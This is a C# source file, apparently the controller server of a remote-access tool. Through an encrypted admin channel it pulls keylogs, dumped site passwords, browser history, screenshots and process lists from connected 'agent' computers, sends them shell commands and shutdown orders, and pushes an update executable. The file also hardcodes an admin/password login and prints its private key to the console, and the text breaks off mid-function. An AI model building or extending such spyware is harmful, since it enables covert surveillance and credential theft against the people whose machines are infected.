using Crypto;
using Google.Protobuf;
using Google.Protobuf.WellKnownTypes;
using HandleCommandProtoBufMSG;
using Network;
using Npgsql;
using Npgsql.PostgresTypes;
using Npgsql.Replication.PgOutput.Messages;
using PostgresUsageClass;
using Serialize_Protobuf_Management;
using System;
using System.Buffers.Text;
using System.Collections.Generic;
using System.ComponentModel.Design;
using System.Data;
using System.Diagnostics.CodeAnalysis;
using System.Diagnostics.Metrics;
using System.Globalization;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection.Metadata;
using System.Reflection.PortableExecutable;
using System.Runtime.Serialization.Json;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using UsingProtobuf;
using static System.Runtime.InteropServices.JavaScript.JSType;

internal class Program
{
    public static string NewstVersion = "V1.1";
    private static string GenerateRandomString()
    {
        Random rand = new Random();
        string str = string.Empty;
        for (int i = 0; i < 32; i++)
        {

            // Generating a random number.
            int randValue = rand.Next(0, 26);

            // Generating random character by converting
            // the random number into character.
            char letter = Convert.ToChar(randValue + 65);

            // Appending the letter to string.
            str = str + letter;
        }
        return str;
    }
    public static Dictionary<string, Net> AgentIDAndItsSocket = new Dictionary<string, Net>();
    public static void AdminManagmentThread()
    {
        string SpecialSessionID = GenerateRandomString();
        Console.WriteLine("Admin Session ID: " + SpecialSessionID);
        ClientRSA clientRSAA = new ClientRSA();
        //clientRSA.MakeFolderForKeys("keys");
        clientRSAA.SetPrivateKeyFromFile("keys/server_private_key.pem");
        Console.WriteLine(clientRSAA.GetPrivateKey());
        Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        socket.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        socket.Bind(new IPEndPoint(0, Protocol.Settings.NetworkSettings.AdministrationPort));
        while (true)
        {
            try
            {
                socket.Listen(1);
                Socket sock = socket.Accept();
                byte[] MSG = new byte[1024];
                int len = sock.Receive(MSG);
                Array.Resize(ref MSG, len);
                MessageFormating MF = new MessageFormating();
                MSG = clientRSAA.DecryptData(MSG);
                Console.WriteLine(Encoding.UTF8.GetString(MSG));
                if (Encoding.UTF8.GetString(MSG) != MF.ConvertToServerReadableMessage(SpecialSessionID))
                {
                    Console.WriteLine("Admin failed to provide correct session ID. Closing connection.");
                    sock.Close();
                }
                else
                {
                    Console.WriteLine("Admin connected.");
                    SymmetricKey symmetricKey = new SymmetricKey(Encoding.UTF8.GetBytes(SpecialSessionID));
                    sock.Send(symmetricKey.Encrypt(Encoding.UTF8.GetBytes("Session ID accepted")));
                    Net net = new Net(sock, symmetricKey);
                    while (true)
                    {
                        string login_attempt = net.ReceiveDecryptedMessageToString();
                        if (login_attempt.Contains("LOGIN"))
                        {
                            string[] spliter = login_attempt.Split(Protocol.Delimiters.Program);
                            if (spliter[1] == "admin" && spliter[2] == "password")
                            {
                                Console.WriteLine("Admin logged in successfully.");
                                net.SendEncryptedStringToServer("LOGIN_SUCCESS");
                                break;
                            }
                            else
                            {
                                Console.WriteLine("Admin login attempt failed. Username " + spliter[1] + " Password " + spliter[2]);
                                net.SendEncryptedStringToServer("LOGIN_FAILED");
                            }
                        }
                    }
                    PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();
                    //(int users, int agents) = GetUserAndAgentCount(postgres);
                    //net.SendEncryptedStringToServer("OVERALL_STATUS" + Protocol.Delimiters.Program + NewstVersion + Protocol.Delimiters.Program + users + Protocol.Delimiters.Program + agents);
                    while (true)
                    {
                        string Request = net.ReceiveDecryptedMessageToString();
                        string[] RequestSplited = Request.Split(Protocol.Delimiters.Program);
                        switch (RequestSplited[0])
                        {
                            case "GIVE_STARTUP_INFO":
                                (int users, int agents) = GetUserAndAgentCount(postgres);
                                net.SendEncryptedStringToServer("OVERALL_STATUS" + Protocol.Delimiters.Program + NewstVersion + Protocol.Delimiters.Program + users + Protocol.Delimiters.Program + agents);
                                net.SendEncryptedStringToServer(GetAllUserAndTheAmoutOfAgentsConnected(postgres));
                                break;
                            case "GIVE_BASIC_USER_INFO":
                                net.SendEncryptedLenAndBytesToServer(GetBasicInfoById(postgres, RequestSplited[1]));
                                break;
                            case "GIVE_AGENT_LIST_INFO":
                                net.SendEncryptedLenAndBytesToServer(GetAllAgents(postgres).ToByteArray());
                                break;
                            case "GIVE_AGENT_INFO":
                                net.SendEncryptedLenAndBytesToServer(GetAgentByComputerId(RequestSplited[1]).ToByteArray());
                                break;
                            case "GIVE_AGENT_CURRENT_RULE":
                                net.SendEncryptedLenAndBytesToServer(GetLastRule(RequestSplited[1]).ToByteArray());
                                break;
                            case "GIVE_ALL":
                                switch (RequestSplited[2])
                                {
                                    case "MESSAGES":
                                        net.SendEncryptedLenAndBytesToServer(GetAllMessages(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "KEYLOG":
                                        net.SendEncryptedLenAndBytesToServer(GetAllKeylogIntervals(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "PROCESS":
                                        net.SendEncryptedLenAndBytesToServer(GetAllProcessInfo(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "HISTORYDUMP":
                                        net.SendEncryptedLenAndBytesToServer(GetAllHistoryDumps(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "PASSWORDDUMP":
                                        net.SendEncryptedLenAndBytesToServer(GetAllPasswordDumps(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "SCREENSHOTS":
                                        net.SendEncryptedLenAndBytesToServer(GetAllScreenshots(RequestSplited[1]).ToByteArray());
                                        break;
                                    case "COMMANDS":
                                        net.SendEncryptedLenAndBytesToServer(GetCommandOutputs(RequestSplited[1]).ToByteArray());
                                        break;

                                }
                                break;
                            case "ADD_CONNECTED_COMPUTER":
                                AddComputerToUser(postgres, RequestSplited[1], RequestSplited[2]);
                                break;
                            case "CHANGE_AGENT_CLIENT_ID":
                                ChangeComputerClientId(postgres, RequestSplited[1], RequestSplited[2]);
                                break;
                            case "DELETE_MESSAGE":
                                DeleteMessageById(RequestSplited[1], long.Parse(RequestSplited[2]));
                                break;
                            case "REMOVE_CONNECTED_COMPUTER":
                                DeleteComputerById(postgres, RequestSplited[1], RequestSplited[2]);
                                break;
                            case "INCOMING_MESSAGE":
                                int size = int.Parse(net.ReceiveDecryptedMessageToString());
                                byte[] data = net.ReceiveDecryptedMessageToBytes(size);
                                switch (RequestSplited[1])
                                {
                                    case "CHANGE_USER_INFO":
                                        ChangeTheUserInfo(postgres, new ChangeUserInfoo(data), RequestSplited[2]);
                                        break;
                                    case "ADD_LAST_RULE":
                                        AddRule(RequestSplited[2], new AgentSingleRuleo(data).GetRule());
                                        break;
                                    case "SEND_COMMAND_TO_AGENT":
                                        SendCommandToAgent(RequestSplited[2], Encoding.UTF8.GetString(data));
                                        break;
                                }
                                break;
                            default:
                                Console.WriteLine("Got Invalid Command : " + Request);
                                break;
                        }
                    }
                }
            }
            catch(Exception ex) { 
                Console.WriteLine("Something went wrong with AdminManagement\n" + ex.ToString());
            }
        }
    }

    public static void SendCommandToAgent(string Computer_ID, string command)
    {
        if (AgentIDAndItsSocket[Computer_ID].IsOnline())
        {
            Net AgentNet = AgentIDAndItsSocket[Computer_ID];
            PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
            Random rand = new Random();
            int randValue = rand.Next(0, int.MaxValue);
            string[] split = command.Split(Protocol.Delimiters.Field);
            if (split.Length > 2)
            {
                Console.WriteLine("Invalid command format. Use: <Type>:<Command> Example: cmd:whoami");
            }
            else
            {
                switch (split[0])
                {
                    case "cmd":
                        AgentDatabaseUsage.InsertCommandToLog(postgres, randValue, command);
                        AgentNet.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.ObeyToServer + Protocol.Delimiters.Interrupt + randValue + Protocol.Delimiters.Interrupt + split[1]);
                        break;
                    case "Power":
                        switch (split[1])
                        {
                            case Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Shutdown:
                                AgentDatabaseUsage.InsertCommandToLog(postgres, randValue, command);
                                AgentNet.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.Power  + Protocol.Delimiters.Interrupt + Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Shutdown);
                                break;
                        }
                        break;
                    case "Agent":
                        switch (split[1])
                        {
                            case "Restart":
                                AgentDatabaseUsage.InsertCommandToLog(postgres, randValue, command);
                                AgentNet.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.Interrupts.Agent + Protocol.Delimiters.Interrupt + Protocol.FunctionalMessages.HandleInterrupt.Interrupts.PowerCommands.Restart);
                                break;
                            default:
                                Console.WriteLine("Unknown Agent command. Use 'Restart'.");
                                break;
                        }
                        break;
                }
                return;
            }
        }
    }
    public static AgentMultipleCommandOutputso GetCommandOutputs(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleCommandOutputo> commandList = new List<AgentSingleCommandOutputo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            command,
            output
        FROM 
            command_output_log",
            postgres.GetConnection()))
        {

            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string commandId = reader.GetInt64(0).ToString();
                    string command = reader.GetString(1);
                    string commandOutput = reader.IsDBNull(2) ? "" : reader.GetString(2);

                    commandList.Add(new AgentSingleCommandOutputo(commandId, command, commandOutput));
                }
            }
        }

        return new AgentMultipleCommandOutputso(commandList);
    }
    public static AgentMultipleScreenShoto GetAllScreenshots(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleScreenShoto> screenshotList = new List<AgentSingleScreenShoto>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            condition,
            received_time,
            file
        FROM 
            screenshots
        ORDER BY 
            received_time DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string condition = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    DateTime timestamp = reader.GetDateTime(2);
                    byte[] screenshot = (byte[])reader.GetValue(3);

                    screenshotList.Add(new AgentSingleScreenShoto(id, condition, timestamp, screenshot));
                }
            }
        }

        return new AgentMultipleScreenShoto(screenshotList);
    }
    public static void AddRule(string Computer_ID, string rule)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);

        using (var cmd = new NpgsqlCommand(@"
        INSERT INTO rules (rules)
        VALUES (@rule)",
            postgres.GetConnection()))
        {
            cmd.Parameters.AddWithValue("@rule", rule);

            cmd.ExecuteNonQuery();
        }
    }
    public static AgentSingleRuleo GetLastRule(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            rules,
            received_time
        FROM 
            rules
        ORDER BY 
            received_time DESC
        LIMIT 1",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                if (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string rule = reader.GetString(1);
                    DateTime timestamp = reader.GetDateTime(2);

                    return new AgentSingleRuleo(id, rule, timestamp);
                }
            }
        }

        return null;
    }
    public static AgentMultiplePasswordDumpo GetAllPasswordDumps(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSinglePasswordDumpo> passwordList = new List<AgentSinglePasswordDumpo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            site,
            username,
            password
        FROM 
            password_dump
        ORDER BY 
            id DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string site = reader.GetString(1);
                    string username = reader.GetString(2);
                    string password = reader.GetString(3);

                    passwordList.Add(new AgentSinglePasswordDumpo(id, site, username, password));
                }
            }
        }

        return new AgentMultiplePasswordDumpo(passwordList);
    }
    public static AgentMultipleHistoryDumpo GetAllHistoryDumps(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleHistoryDumpo> historyList = new List<AgentSingleHistoryDumpo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            condition,
            site,
            browser,
            profile,
            visit_time
        FROM 
            history_dump
        ORDER BY 
            visit_time DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string condition = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    string site = reader.GetString(2);
                    string browser = reader.GetString(3);
                    string profile = reader.IsDBNull(4) ? "" : reader.GetString(4);
                    DateTime timestamp = reader.GetDateTime(5);

                    historyList.Add(new AgentSingleHistoryDumpo(id, condition, site, browser, profile, timestamp));
                }
            }
        }

        return new AgentMultipleHistoryDumpo(historyList);
    }
    public static AgentMultipleProcessInfoo GetAllProcessInfo(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleProcessInfoo> processList = new List<AgentSingleProcessInfoo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            process_name,
            working_time
        FROM 
            system_info
        ORDER BY 
            working_time DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string processName = reader.GetString(1);
                    long workingTime = reader.GetInt64(2);

                    processList.Add(new AgentSingleProcessInfoo(id, processName, workingTime));
                }
            }
        }

        return new AgentMultipleProcessInfoo(processList);
    }
    public static AgentMultipleKeylogIntervalo GetAllKeylogIntervals(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleKeylogIntervalo> keylogList = new List<AgentSingleKeylogIntervalo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            condition,
            received_time,
            key_interval
        FROM 
            keylog
        ORDER BY 
            received_time DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string condition = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    DateTime receivedTime = reader.GetDateTime(2);
                    string keyInterval = reader.GetString(3);

                    keylogList.Add(new AgentSingleKeylogIntervalo(id, condition, receivedTime, keyInterval));
                }
            }
        }
        postgres.CloseAll();
        return new AgentMultipleKeylogIntervalo(keylogList);
    }
    public static bool DeleteMessageById(string Computer_ID, long messageId)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);

        using (var cmd = new NpgsqlCommand("DELETE FROM messages WHERE id = @id", postgres.GetConnection()))
        {
            cmd.Parameters.AddWithValue("@id", messageId);
            int rowsAffected = cmd.ExecuteNonQuery();
            postgres.CloseAll();
            return rowsAffected > 0;
        }
    }
    public static AgentMultipleMessagess GetAllMessages(string Computer_ID)
    {
        PostgresUsage postgres = AgentDatabaseUsage.SetupConnection(Computer_ID);
        List<AgentSingleMessagee> messageList = new List<AgentSingleMessagee>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            id,
            condition,
            received_time,
            message
        FROM 
            messages
        ORDER BY 
            received_time DESC",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string id = reader.GetInt64(0).ToString();
                    string condition = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    DateTime receivedTime = reader.GetDateTime(2);
                    string message = reader.GetString(3);

                    messageList.Add(new AgentSingleMessagee(id, condition, receivedTime.ToLocalTime(), message));
                }
            }
        }
        postgres.CloseAll();
        return new AgentMultipleMessagess(messageList);
    }
    public static bool ChangeComputerClientId(PostgresUsage postgres,string computerId, string newClientId)
    {

        using (var transaction = postgres.GetConnection().BeginTransaction())
        {
            try
            {
                using (var cmd = new NpgsqlCommand("UPDATE agent_data SET client_id = @new_client_id WHERE computer_id = @computer_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@new_client_id", newClientId);
                    cmd.Parameters.AddWithValue("@computer_id", computerId);
                    cmd.ExecuteNonQuery();
                }
                // Update connected_computer
                using (var cmd = new NpgsqlCommand("UPDATE connected_computer SET client_id = @new_client_id WHERE computer_id = @computer_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@new_client_id", newClientId);
                    cmd.Parameters.AddWithValue("@computer_id", computerId);
                    cmd.ExecuteNonQuery();
                }

                transaction.Commit();
                return true;
            }
            catch(Exception ex)
            {
                Console.WriteLine(ex);
                transaction.Rollback();
                return false;
            }
        }
    }

    public static AgentSingleInfoo GetAgentByComputerId(string computerId)
    {
        PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            ad.computer_id,
            ad.client_id,
            ad.name,
            ad.is_online,
            ad.is_require_support,
            ad.version,
            ad.description,
            ad.problem_description
        FROM 
            agent_data ad
        WHERE 
            ad.computer_id = @computer_id",
            postgres.GetConnection()))
        {
            cmd.Parameters.AddWithValue("@computer_id", computerId);

            using (var reader = cmd.ExecuteReader())
            {
                if (reader.Read())
                {
                    string computerIdResult = reader.GetString(0);
                    string clientId = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    string name = reader.IsDBNull(2) ? "" : reader.GetString(2);
                    bool isOnline = reader.GetBoolean(3);
                    bool isRequireSupport = reader.GetBoolean(4);
                    string version = reader.GetString(5);
                    string description = reader.GetString(6);
                    string problemDescription = reader.IsDBNull(7) ? "" : reader.GetString(7);

                    return new AgentSingleInfoo(
                        computerIdResult,
                        clientId,
                        name,
                        isOnline,
                        isRequireSupport,
                        version,
                        description,
                        problemDescription
                    );
                }
            }
        }

        return null;
    }
    public static AgentListInfoo GetAllAgents(PostgresUsage postgres)
    {
        List<AgentSingleListInfoo> agentList = new List<AgentSingleListInfoo>();

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            ad.computer_id,
            ad.client_id,
            ad.is_online,
            ad.is_require_support,
            ad.version
        FROM 
            agent_data ad
        ORDER BY 
            ad.computer_id",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string computerId = reader.GetString(0);
                    string clientId = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    bool isOnline = reader.GetBoolean(2);
                    bool isRequireSupport = reader.GetBoolean(3);
                    string version = reader.GetString(4);

                    agentList.Add(new AgentSingleListInfoo(
                        computerId,
                        clientId,
                        isOnline,
                        isRequireSupport,
                        version
                    ));
                }
            }
        }

        return new AgentListInfoo(agentList);
    }
    public static void DeleteComputerById(PostgresUsage postgres, string computerId, string clientId)
    {
        using (var cmd = new NpgsqlCommand("DELETE FROM connected_computer WHERE computer_id = @computer_id AND client_id = @client_id", postgres.GetConnection()))
        {
            cmd.Parameters.AddWithValue("@computer_id", computerId);
            cmd.Parameters.AddWithValue("@client_id", clientId);
            int rowsAffected = cmd.ExecuteNonQuery();
        }
    }
    public static void AddComputerToUser(PostgresUsage postgres, string computerID, string clientId) {
        try
        {
            PostgresUsage test = AgentDatabaseUsage.SetupConnection(computerID);
            test.CloseAll();
            using (var cmd = new NpgsqlCommand("INSERT INTO connected_computer(client_id, computer_id) VALUES(@client_id, @computer_id)", postgres.GetConnection()))
            {
                cmd.Parameters.AddWithValue("@computer_id", computerID);
                cmd.Parameters.AddWithValue("@client_id", clientId);
                cmd.ExecuteNonQuery();
            }
        }
        catch (Exception ex)
        {
            Console.WriteLine("Failed To create a new Database or add to the user\n" + ex.ToString());
        }
    }

    public static void ChangeUserInfo(PostgresUsage postgres, string clientId, string changedUsername, string changedFirstName, string changedLastName, string changedDescription)
    {
        

        using (var transaction = postgres.GetConnection().BeginTransaction())
        {
            try
            {
                // Update username
                using (var cmd = new NpgsqlCommand("UPDATE login SET username = @username WHERE client_id = @client_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@username", changedUsername);
                    cmd.Parameters.AddWithValue("@client_id", clientId);
                    cmd.ExecuteNonQuery();
                }

                // Update user data
                using (var cmd = new NpgsqlCommand("UPDATE user_data SET FirstName = @firstname, LastName = @lastname, Description = @description WHERE client_id = @client_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@firstname", changedFirstName ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@lastname", changedLastName ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@description", changedDescription ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@client_id", clientId);
                    cmd.ExecuteNonQuery();
                }

                transaction.Commit();
            }
            catch
            {
                transaction.Rollback();
            }
        }
    }
    public static (int totalUsers, int totalAgents) GetUserAndAgentCount(PostgresUsage postgres)
    {

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            COUNT(DISTINCT l.client_id) as total_users,
            COUNT(cc.computer_id) as total_agents
        FROM 
            login l
        LEFT JOIN 
            connected_computer cc ON l.client_id = cc.client_id",
            postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                if (reader.Read())
                {
                    int totalUsers = reader.GetInt32(0);
                    int totalAgents = reader.GetInt32(1);
                    return (totalUsers, totalAgents);
                }
            }
        }

        return (0, 0);
    }
    public static void ChangeTheUserInfo(PostgresUsage postgres, ChangeUserInfoo change, string clientID) {
        using (var transaction = postgres.GetConnection().BeginTransaction())
        {
            try
            {
                // Update username
                using (var cmd = new NpgsqlCommand("UPDATE login SET username = @username WHERE client_id = @client_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@username", change.GetChangedUsername());
                    cmd.Parameters.AddWithValue("@client_id", clientID);
                    cmd.ExecuteNonQuery();
                }

                // Update user data
                using (var cmd = new NpgsqlCommand("UPDATE user_data SET FirstName = @firstname, LastName = @lastname, Description = @description WHERE client_id = @client_id", postgres.GetConnection(), transaction))
                {
                    cmd.Parameters.AddWithValue("@firstname", change.GetChangedFirstName() ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@lastname", change.GetChangedLastName() ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@description", change.GetChangedDescription() ?? (object)DBNull.Value);
                    cmd.Parameters.AddWithValue("@client_id", clientID);
                    cmd.ExecuteNonQuery();
                }

                transaction.Commit();
            }
            catch
            {
                transaction.Rollback();
            }
        }
    }
    public static byte[] GetBasicInfoById(PostgresUsage postgres, string clientId)
    {

        using (var cmd = new NpgsqlCommand(@"
        SELECT 
            l.username,
            ud.FirstName,
            ud.LastName,
            ud.Description,
            l.received_time,
            ARRAY_AGG(cc.computer_id) FILTER (WHERE cc.computer_id IS NOT NULL)
        FROM 
            login l
        LEFT JOIN 
            user_data ud ON l.client_id = ud.client_id
        LEFT JOIN 
            connected_computer cc ON l.client_id = cc.client_id
        WHERE 
            l.client_id = @client_id
        GROUP BY 
            l.username, ud.FirstName, ud.LastName, ud.Description, l.received_time",
            postgres.GetConnection()))
        {
            cmd.Parameters.AddWithValue("@client_id", clientId);

            using (var reader = cmd.ExecuteReader())
            {
                if (reader.Read())
                {
                    string username = reader.GetString(0);
                    string firstName = reader.IsDBNull(1) ? "" : reader.GetString(1);
                    string lastName = reader.IsDBNull(2) ? "" : reader.GetString(2);
                    string description = reader.IsDBNull(3) ? "" : reader.GetString(3);
                    DateTime timestamp = reader.GetDateTime(4);

                    List<string> computerIds = new List<string>();
                    if (!reader.IsDBNull(5))
                    {
                        string[] ids = (string[])reader.GetValue(5);
                        computerIds = new List<string>(ids);
                    }

                    return new Serialize_Protobuf_Management.userInfoo(username, firstName, lastName, description, timestamp, computerIds).ToByteArray();
                }
            }
        }

        return null;
    }

    public static string GetAllUserAndTheAmoutOfAgentsConnected(PostgresUsage postgres)
    {
        string output = "";
        using (var cmd = new NpgsqlCommand("SELECT l.client_id, l.username, COUNT(cc.computer_id) as agent_count FROM login l LEFT JOIN connected_computer cc ON l.client_id = cc.client_id GROUP BY l.client_id, l.username ORDER BY agent_count DESC", postgres.GetConnection()))
        {
            using (var reader = cmd.ExecuteReader())
            {
                while (reader.Read())
                {
                    string clientId = reader.GetString(0);    // client_id
                    string username = reader.GetString(1);     // username
                    long agentCount = reader.GetInt64(2);      // agent_count (COUNT returns bigint)
                    output += $"ID {clientId}, User: {username}, Connected Agents: {agentCount}\n";
                }
            }
        }
        return output;
    }
    private static void Main(string[] args)
    {
        Thread t = new Thread(() => AdminManagmentThread());
        t.IsBackground = true;
        t.Start();
        Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        socket.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true);
        socket.Bind(new IPEndPoint(0, Protocol.Settings.NetworkSettings.DefaultServerPort));
        socket.Listen(1);
        Socket sock = socket.Accept();



        ServerFunction(sock);

        Console.ReadLine();

        //PostgresUsage postgres = ManagementDatabaseUsage.SetupConnection();
        //if (postgres != null)
        //{
        //    UsingProtobuf.SimpleStringOutputt testing = new SimpleStringOutputt("condition", "action", "this is a test");
        //    Console.WriteLine("The Output -> " + testing.GetOutput());
        //    Console.WriteLine("converting to byte array");
        //    byte[] byteArray = testing.ToByteArray();
        //    Console.WriteLine("Byte array length: " + byteArray.Length);

        //    SimpleStringOutputt simpleString = new SimpleStringOutputt(byteArray);

        //    Console.WriteLine("The Output from byte array -> " + simpleString.GetOutput());

        //    //Console.WriteLine("Username: ");
        //    //string username = Console.ReadLine();
        //    //Console.WriteLine("Password: ");
        //    //string password = Console.ReadLine();
        //    //ManagementDatabaseUsage.CreateNewUser(postgres, username, password);
        //    //string computerID = Console.ReadLine().ToLower();
        //    //ManagementDatabaseUsage.ConnectClientwithComputer(postgres, username, computerID);

        //    //postgres = AgentDatabaseUsage.SetupConnection(computerID);
        //    //Console.WriteLine("What Message you want to add:");
        //    //string msg = Console.ReadLine();
        //    //AgentDatabaseUsage.InsertMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //    //Console.WriteLine("Deleting the message you just added...");
        //    //AgentDatabaseUsage.DeleteMessage(postgres, msg);
        //    //AgentDatabaseUsage.PrintAllMessages(postgres);
        //}
    }
    public static void ServerFunction(Socket sock, byte[] oldKey = null)
    {
        string NewstVersion = "V1.1";


        Console.WriteLine("Starting Server..."); // receive any connection
        byte[] key = ClientRSA.ManageAndGetSymmetricKeyExchange(sock);
        if (key != null)
        {
            Net net = new Net(sock, key);

            string MSG = net.ReceiveDecryptedMessageToString();
            Console.WriteLine("Received Message: " + MSG);
            string AgentVersion = MSG.Split("is ")[1];
            Console.WriteLine("Agent Version is: " + AgentVersion);

            if (AgentVersion == NewstVersion)
            {
                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                Console.WriteLine("Agent is up to date.");
                MSG = net.ReceiveDecryptedMessageToString();
                if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Test)
                {
                    net.SendEncryptedStringToServer("whoami");
                    MSG = net.ReceiveDecryptedMessageToString();
                    if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.Fail)
                    {
                        Console.WriteLine("Agent failed whoami command.");
                        return;
                    }
                    Console.WriteLine("Received whoami output: " + MSG);
                    MSG = net.ReceiveDecryptedMessageToString();
                    if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.WaitToConfirm)
                    {
                        net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ServerConfirm);
                        byte[] MsgOrKey = net.ReceiveDecryptedMessageToBytes();
                        try { 
                            MSG = Encoding.UTF8.GetString(MsgOrKey);
                            Console.WriteLine(MSG);
                        }catch {
                            Console.WriteLine("Received old key from Agent for confirmation.");
                        }
                        if (MSG == Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ReadyForCommand)
                        {
                            Console.WriteLine("Agent is ready for commands.");
                            MSG = net.ReceiveDecryptedMessageToString();
                            if (MSG == Protocol.FunctionalMessages.RuleProcess.AskRules)
                            {
                                Console.WriteLine("Agent is asking for rules.");

                                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.RuleProcess.YesAnswer);
                                PostgresUsage postgres = AgentDatabaseUsage.SetupConnection("wdad1");
                                net.SendEncryptedStringToServer(AgentDatabaseUsage.GetLastRule(postgres));
                                AgentDatabaseUsage.ClearCommandOutputLog(postgres);
                                AgentIDAndItsSocket.Add("wdad1", net);
                                Functionality.CommandAndReceiveMessagesFromAgent(postgres, net);
                            }
                        }
                        else
                        {
                            if (MsgOrKey == oldKey) { 
                                Console.WriteLine("Agent confirmed old key successfully.");
                                net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm);
                                ServerFunction(sock);
                            }
                            else
                                Console.WriteLine("Agent don't have the old key or the message was wrong");
                            return;
                        }
                    }
                    else
                    {
                        Console.WriteLine("OTHER MESSAGE: " + MSG);
                    }
                }

            }
            else
            {
                Console.WriteLine("Client is outdated. Sending update...");

                if (!Directory.Exists("Versions"))
                {
                    Console.WriteLine("Critical Error: Versions directory not found");
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                    return;
                }

                string path = Path.Combine("Versions", NewstVersion, "AutoUpdate.exe");

                if (!File.Exists(path))
                {
                    Console.WriteLine($"Critical Error: Version {NewstVersion} not found at {path}");
                    net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.None);
                    return;
                }

                try
                {
                    // Send update notification
